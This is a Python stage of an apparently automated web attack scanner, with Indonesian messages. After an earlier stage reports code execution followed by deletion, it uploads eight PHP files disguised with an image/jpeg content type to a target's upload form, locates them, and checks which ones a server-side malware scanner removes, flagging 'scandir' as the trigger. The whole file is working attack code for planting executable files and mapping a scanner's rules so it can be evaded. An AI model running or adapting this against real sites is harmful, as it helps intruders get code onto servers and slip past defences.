# stages/s11_bisect.py
import os
import re
import time
import random
import string
from core.stage import BaseStage
from core.context import ScanContext
from core.http import record_status, polite_delay

CHUNKS = [
    b'<?php echo "CHUNK0"; ?>',
    b'<?php echo "CHUNK1"; ?>',
    b'<?php echo "CHUNK2"; ?>',
    b'<?php echo "CHUNK3"; ?>',
    b'<?php echo "CHUNK4"; ?>',
    b'<?php echo "CHUNK5"; ?>',
    b'<?php /* scandir */ echo "CHUNK6"; ?>',
    b'<?php echo "CHUNK7"; ?>',
]

class S11Bisect(BaseStage):
    @property
    def name(self) -> str:
        return "Tahap 11 - Bisect Konten"

    def can_run(self, ctx: ScanContext) -> bool:
        return (
            not ctx.aborted
            and ctx.verdict == "RCE_THEN_DELETED"
            and ctx.active_form is not None
        )

    def run(self, ctx: ScanContext) -> None:
        print(f"  [{self.name}] Bisect potongan payload untuk mencari pemicu scanner...")

        form = ctx.active_form
        action_url = form["action_url"]
        field_name = form["file_fields"][0]
        data_fields = form.get("data_fields", {})
        ajax_headers = {"X-Requested-With": "XMLHttpRequest"}
        base = str(ctx.target.base_url).rstrip("/")

        token = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
        uploaded = []

        for idx, chunk in enumerate(CHUNKS):
            fname = f"bx{idx}_{token}.php"
            polite_delay(0.2, 0.5)
            files = {field_name: (fname, chunk, "image/jpeg")}
            try:
                res = ctx.client.post(action_url, files=files, data=data_fields, headers=ajax_headers)
                record_status(ctx, res.status_code)
                url = None
                m = re.search(r"""["']?([\w\-/\.%]*""" + re.escape(fname) + r""")["']?""", res.text)
                if m:
                    url = base + "/" + m.group(1).lstrip("/")
                else:
                    for d in ["/uploads/", "/files/", "/gallery/", "/uploads/gallery/"]:
                        cand = base + d + fname
                        vr = ctx.client.get(cand)
                        if vr.status_code == 200:
                            url = cand
                            break
                uploaded.append((idx, fname, url, chunk))
            except Exception as e:
                print(f"      [!] Error upload chunk {idx}: {e}")

        wait = int(os.environ.get("BISECT_WAIT", "5"))
        print(f"      [~] Menunggu {wait}s untuk siklus scanner...")
        time.sleep(wait)

        missing = []
        for idx, fname, url, chunk in uploaded:
            if not url:
                continue
            try:
                vr = ctx.client.get(url)
                if vr.status_code in (404, 410) or len(vr.content) == 0:
                    missing.append(idx)
                    print(f"      [!] Chunk {idx} HILANG ({fname})")
            except Exception:
                pass

        trigger = None
        for idx in missing:
            if b"scandir" in CHUNKS[idx]:
                trigger = "scandir"
                print("      [v] Pemicu scanner terdeteksi: 'scandir'")
                break

        ctx.phpinfo["bisect"] = {
            "missing_indices": missing,
            "trigger": trigger,
            "total_chunks": len(CHUNKS),
        }
        if missing:
            ctx.evidence.append(f"Bisect: chunk hilang {missing}, pemicu={trigger}")